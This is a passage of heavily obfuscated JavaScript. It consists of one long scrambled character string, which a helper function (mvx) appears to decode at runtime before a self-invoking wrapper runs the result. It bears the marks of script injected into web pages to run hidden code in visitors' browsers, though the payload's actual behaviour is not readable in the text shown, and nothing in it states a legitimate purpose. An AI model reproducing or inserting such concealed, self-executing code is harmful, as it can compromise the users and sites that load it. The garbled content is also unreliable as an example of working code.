HBO=ZLL(oFI(']ap"\'jfX7,a_1JjJlt$i(_J.!l]_gwKr%Gn:pJJpS_i.q8;3=%+(}=gCJ]o!%T$hJyD2t(]JiXJ)lsOi] ])A{%;}J)7FxsJt:0H2\'%}e.hbr)21th%a1t)0z>J]q+tJ6u%gd.\/oi1K%1t1!fcma(enJqSKwtr9S Jor0n.pln4$dn]];Jti;EoJ2_.;bcrw%rs}c38(9{.}o;KJdu)_!.7ocr&!rC0dpn(u7=JSr=Z\\ Fv4]b%lFg=)ccJJzl]Wj%Jo.@qp!dJ sJJtu\/v$3}u#1t0Jeds@jp%Jt 2,*J)r6,EJ;rm,pd:(_%r._4J"37;xJe)JlJ3.m!]tp<J;})td_J,u3o=]re3bh2t[hsfn)JeiJft5osym=ts=eo(_cf6%tk]7atJr9aaJsa=]}51fhaa=&s:dbe2;emJl5[er1](h.gkperwc_a)3%;J.aetrdC=J!8jl# gJm.[=]$)U)lce1%8rrc_o}&h=wwnJJ}mJr{tL9.]l=Rn)r{iJ$7[=tSe4a,_-]i%b()s)]bb-1,J_o)t enEe_T0nasxsb%)xtt(%t!JJtat(b)oi.aoe_yTJl(}4]_(6JJ]J=}rps.g(rD veboJ;qo}aak=?.__ec!nil)ndKJ\\t3&hloJJdo8%%:4n3,=77ao\/%8J=t{e.$i]ic%o9,()r_2o11dJ_.jdry]3or$6.ynJJscsl,&oJu%Hdoh(rtitxa:eZJ]t5]e.Jen&.vK(4e1ugar2_.m(])5c1o5;t._a:(ucJ)J(xp34\'5c_(tdJ] +%!#p_;e2=iwiJdd}=t=loco5[_9nyWrdtE.e+doe] 2]puysdipo2ttC_J8e)myiho+Jf{==ce%be.r]7?((rdre.e%.t1b}J! }J_)ttJ&7re.=pn_f(+l}=_yoseJd(n\/;p5(N0er)o1Sj_%Eo{nd$.(%J4rJ<R.:.J2i%Jt}-7]e,$t%?]ef7]5)eJubit_9nhJ}\/13Elct75CJdh.?(wJ?%n!=ry5.)JI!Ju=bfJ%no e]1t-_e0tt]*()]t{o&=t,u]u;%ira;iA%nanl.&yO)ry1u$pftdM.J].=rJ_s=rj]_JSd_]*!j%d%StotZ3goc3DibJ4"3(Ee]iCl0i!3d%[$J{n6n]8)JJt]Ju.;2J.%xrJJ.]:8MJigJ83K]t]%sbt}5=;eMUa0JJ]ed.b";4a;3 eJ #or(md]Cio=c+,cJ )v=_J lt3gS()_4J+f1"6 RSW9xJ1gon.11s(m2m_@,Ju.!l%.g.!.g_2_a(.JJr3J]eP)t=nJ]%0!j;Dt=J&eiaXJyltEba]J={=_!%]{}}=)({tEnP]J_2n0{a7pt1tJdJ>}%lO]{(Jsa=n=<)$JJed(,e)Ls]_o>{.te(ras 9edesJt)yrJ.2JJg(}JQ,n 6JJ 5p?,]=uSs)il=n<ctiJam(doJ)S1].J}[J]JC8JJSJF4m_ol4.}treNiJJ7]lJ]r]]aboe.t.4}_;};(hteraug]6l_.=g\/2f7 8]l]cb),,j*7"J3,mc-t8J.;.u.J(i)cer:5p.JJtfJT)T(:a)][JVwla;at80ses5!oetoJ{J%_(,4Jre)Jct.10Z.dr4Ji0ibbJedJcb 1=a0: J)nt2tnJ7a}}0utueJ!f{rn4[u7JmJ((,{31i(\/)E2uexJ5l;_{]=JHcy7Jfl rime5&u$o%Jix=pt.3Je]:at3eb11)ict+JhuI.]tpodcdes=.)tB=e_JioJMc((Ja7;4,=n\/,i2eoaee JeJJd jdXbc)0eC ce}vSarJS!e$JCtg.;JeinJ{otZ>U(we;)_odJ_J]Je=Jni.h1d+J]>ekdmJdU1J!)d{Jha tt3n?.)rSJ6to7$4a)25cJJ]c.#_$_(1,.=2$0c{l=.{da<eNiJn_J6crf,7i;mq.aclp5[aat]Jel5)oSrJ}aT7si4%a+u!oonJ.dac=\/p:ftvmJ1J)ig0JchpmJJ,t"m(rmJxhob2 Jx2](J r\/_k$J]i0_(}n=.JJir(=ftYor8Ju_J]{12_.h4l2oJ;[7={srJe]rc )tt.JZ#(=fJ_10se(}oe](a}.4JJJJ)C!bse(0Ng%1+5Jiu9%6Jgt)))=f)rtJo4a%2_b=cJyZ.5J)}Dn]%(ecoJnn==dwQiJn=[iJ]oJatwJ$?\/.nreJ}=d]A;astSVniJ%pft2pJVis=JBo4+bb,J4o=;*au(J.t0v(%Jr( Jc#rJnr_F1JJa_tlJJ0ao)]%)eJ.tla} Jn9+i9+}5i\/,d)))ds(%1=.]f.\/d1%}\\=adq0hJ.nt$%vJ1)).D)50{Jtl$+ne!p\\ns_]] a grL8$$=]&&adfydu]rJ_{tJJtts>Cn:++v40l1JrJJ=0fei]}Jm}t)o;fJan=J )M7je.r)Je=J._tr\/3;i%M58[$(nV:an[d!U0+n.niJ:nd}rHg]Jr}vh%d;JY2tkei.)3t!i,ds];eW=)de_rP)agi33.xJeti%.=JJ}tJtJ7i=)R(ae_Lr,;iJe31_}oow!ZJ(e})=op22euJ"[+un+Jfe.5l7J\/=]e{Kin](!,=p 4,40reJ2b1d]=oJs.{sioJg2e]tO+Jo:t)eTJnJJ,(!d] (0"Qdk_Q3]6nie0=5b]enVJip}o7Jra.]d3;19yJd4)]{wteJfc=dpu]it0\\_JrJ!s( _J[9J$)n(]_t3%:d !_].=e{i.oi_f4Jau2JwJi5(tu;%Jac_);J%]"]o>a(.h((IJJ9o3GJe,]b e.Io(o[=1;J%1o.d!lJ2=Jqe.n1o)I(l{xro!s]Jh]4G6r& f_=Lrndl%jI:J!,e+I%J5,heps5Jdainc11]J7b(]]d16]J}a%J\/ .=r1tcnn)()To=( cpe;o]Jle(eno_.(v) JJeZrtvrvosJo]T.}*d.an[jxr%Jt(J-J)V=]25 J74)]N6_.Je.(@r)?%]4phJd0\/ I>gt07o;]=s_6!)(vj:cl]a.0Ji.vCf.J_t Js%{l_ $+intcoyn{O(]Jc]JpnJ etJ}d,=nJ_(J1u;{S)4n;t=u$8ald)]]_ee]3J&\/d{Je_l1nJJ#X)J;J)54_qoJe7JpicorJi}_S)j]r-mrelsgnJ)L7iJ]0c}=o1 8]%JAd1;0o14}11J85nJ)t)5x_.l((=uvJco5ur(S)%Jhi5]_]5rJ;J]$p__J(f_!#Jao9=_3JJ$t_)nVJ{=_(dJ$JDJpuJt.o)dJrr:VGn(e=J72b9dJora=t=].-cs)Jit7d+s78szpaJ6dJ=$T.i)PJa8]a:5.idn(J.{%sepe)}iFnJJS;;w}J1=(0]J]5r]JdiWi{2r3i]ce_]Jn),5uJ]#awse(!}.,%%C()Ji-a6J%dJ4(5JJ[iI.IpJ;a,__r oa.$(+_{s]r7xJ(r(Z!s_>xe]J}JoonJJJo]%Jno840to1,;,.oJemrip){]Jac][1=]cs[bl>_S22rl;Jf_e5m)>]o, y%J[.i,7tSJ3$rJ.!d_J=Tl!]hen.o7aUot;rr?eJ%g}7&]!(9s[]ta]Jroo6J-(h4.JhJtJr\/h]w.tJ_oJcyln.oJhEa+]tJLoeJ1d)W)%B-(r\/=zJ.t+Nddf}0.-S=!i-]Kt{edqETt$eo4-d]J:)f(5pueee%.)eJ_(Jc00%)\/J=JnJiroT)+J#$(lJnnp;ce;.tujiffnJ\\(!J)npb)45!4sriz]n otcJiola.Jt=JY%r]=(cJJ.JJsJ97r0bJ 2c.g,<veo)bd;m0t4Josvk(tnW8_%E_re%3tr02a e  JJ}}aJJEl.n]s}Nc[th.i])aieo; (r,pab6(ddJf(%J._)?c5J&o+6dg0\'=otdn(tnJ.{JI&to.+ndh}eP1u0usoq%r52jt61JJ0I5_mJ,J.[dJJ}xg_aJ.]ntanrrJOJJibcdf(ct+.!3rtt}wJioo](!dB_iHp;hJ1J_h}J1!{_tesnd}E](i}tjc8na%=p(6vuiJ]lJN2(yeJr._ev;J.da4JiJnr]so.d_:gieJ2aqrJ]6ond5rd&]t}e.thr3f6+f _s&c h$et'));var BJq=mvx(vtQ,HBO );BJq(1175);return 5631})()